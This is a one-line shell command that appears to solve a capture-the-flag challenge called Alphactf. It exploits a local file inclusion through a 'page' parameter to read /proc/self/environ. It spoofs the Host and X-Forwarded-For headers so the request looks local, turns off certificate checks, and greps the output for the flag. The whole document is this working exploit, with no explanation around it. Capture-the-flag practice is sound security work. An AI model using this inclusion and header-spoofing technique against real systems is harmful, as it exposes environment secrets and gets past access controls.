curl -k 'https://hidden-85606b6ca22e.challs.alphabit.club:9305/?page=/proc/self/environ' \
  -H 'Host: php.localhost' \
  -H 'X-Forwarded-For: 127.0.0.1' \
  | tr '\0' '\n' | grep -aoE 'Alphactf\{[^}]*\}'
